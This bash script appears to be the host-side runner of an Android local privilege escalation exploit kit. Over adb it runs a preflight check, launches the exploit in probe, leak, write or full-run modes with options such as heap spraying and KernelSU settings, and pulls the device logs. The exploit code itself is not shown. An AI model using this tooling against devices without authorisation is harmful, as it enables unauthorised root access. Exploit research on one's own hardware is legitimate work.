#!/bin/bash
# 03-run-from-host.sh - preflight, run one mode, then pull the device logs.
#
# Usage:
#   ./03-run-from-host.sh                 # full run
#   MODE=probe ./03-run-from-host.sh
#   MODE=leak  ./03-run-from-host.sh
#   MODE=write ./03-run-from-host.sh
#   ALLOW_KSU_LOADED=1 MODE=run ./03-run-from-host.sh
set -eu
HERE=$(cd "$(dirname "$0")" && pwd)
DEST=${DEST:-/data/local/tmp/lpe}
MODE=${MODE:-run}
LOGDIR=${LOGDIR:-$HERE/logs}
mkdir -p "$LOGDIR"
LOG="$LOGDIR/host-run-$(date +%Y%m%d-%H%M%S).log"
exec > >(tee -a "$LOG") 2>&1

echo "=== 03-run host log: $LOG ==="
adb wait-for-device

rc=0
adb shell sh "$DEST/01-check.sh" || rc=$?
if [ "$rc" = 0 ]; then
  ENVS=""
  for v in LPE_KSUD LPE_PKG ALLOW_KSU_LOADED ALLOW_SECOND SPRAY CPU LOG; do
    eval "val=\${$v:-}"
    [ -n "$val" ] && ENVS="$ENVS $v=$val"
  done
  echo "--- device run: mode=$MODE$ENVS"
  adb shell "$ENVS sh $DEST/02-run.sh $MODE" || rc=$?
else
  echo "--- preflight failed, not running the exploit"
fi

echo "--- device logs:"
adb shell "ls -l $DEST/logs" 2>/dev/null || true
mkdir -p "$LOGDIR/device"
adb pull "$DEST/logs" "$LOGDIR/device" 2>/dev/null || \
  echo "(adb pull failed - device may have rebooted; pull later)"
echo "host log: $LOG"
exit "$rc"
